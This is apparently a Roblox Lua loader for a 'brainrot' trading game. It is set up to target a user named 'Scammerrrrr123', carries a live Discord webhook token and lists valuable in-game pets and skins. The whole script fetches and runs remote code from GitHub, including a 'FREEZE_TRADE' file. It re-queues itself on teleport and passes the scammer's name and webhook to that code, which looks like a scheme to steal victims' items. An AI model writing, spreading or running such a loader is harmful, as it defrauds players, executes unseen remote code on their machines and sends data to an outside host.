local TARGET_USER = "Scammerrrrr123"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1540561703639580683/oDbY5S-KqEaG_ix6KaNDQZ5Xd_2GnJKfQpBQe01ZidpptBG0MpOyRxBGVIvm_ZEoY88x"

local TargetBrainrots = {
    ["Hydra Dragon Cannelloni"] = true,
    ["Rico Dinero"] = true,
    ["Garama and Madundung"] = true,
    ["Phoenix"] = true,
    ["Dragon Skeletonini"] = true,
    ["Hydra Serpent"] = true,
    ["Plant Bros"] = true,
    ["Strawberry Elephant"] = true,
    ["Orchidox"] = true,
    ["Skibidi Toilet"] = true,
    ["Meowl"] = true,
    ["Los Dragons"] = true,
    ["La Craft Machine"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Christmas"] = true,
    ["Candy"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true
}

local TargetGears = {
    
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/chocolascript-glitch/FREEZE_TRADE/refs/heads/main/.lua"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)